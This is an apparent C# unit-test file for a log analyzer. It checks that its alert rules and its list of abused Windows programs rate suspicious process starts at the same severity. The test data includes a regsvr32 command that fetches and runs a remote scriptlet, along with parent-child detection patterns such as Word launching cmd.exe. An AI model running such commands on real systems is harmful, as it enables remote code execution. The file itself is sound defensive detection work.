using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using LogAnalyzer.Infrastructure;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>The alerts and the list of Windows programs judge the same start alike.</summary>
    public class SessionReview10OneOpinionTests
    {
        private const string Sys = @"C:\Windows\System32\";
        [Theory]
        [InlineData("regsvr32.exe", "regsvr32.exe /s /n /u /i:http://203.0.113.5/a.sct scrobj.dll", @"C:\Windows\explorer.exe", "High")]
        [InlineData("regsvr32.exe", @"regsvr32.exe /s /i:C:\t\a.sct scrobj.dll", @"C:\Windows\explorer.exe", "Medium")]
        [InlineData("cmd.exe", "cmd.exe", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "High")]
        [InlineData("powershell.exe", "powershell.exe", @"C:\Windows\System32\inetsrv\w3wp.exe", "High")]
        [InlineData("whoami.exe", "whoami", @"C:\Program Files\Microsoft SQL Server\MSSQL\Binn\sqlservr.exe", "High")]
        public void The_alert_and_the_list_agree(string program, string line, string parent, string severity)
        {
            var e = Started(Sys + program, line, parent);
            Assert.Equal(severity, EventRules.Judge(e)?.Severity);
            Assert.Contains(new AnalysisEngine().AnalyzeEvents([e]), i => i.Severity == severity);
            Assert.Equal(severity, Assert.Single(new LolbasEngine().Analyze([e])).Severity);
        }

        [Fact]
        public void Registering_a_library_stays_ordinary() => Assert.Null(EventRules.Judge(Started(Sys + "regsvr32.exe", "regsvr32.exe /s scrobj.dll")));
    }
}
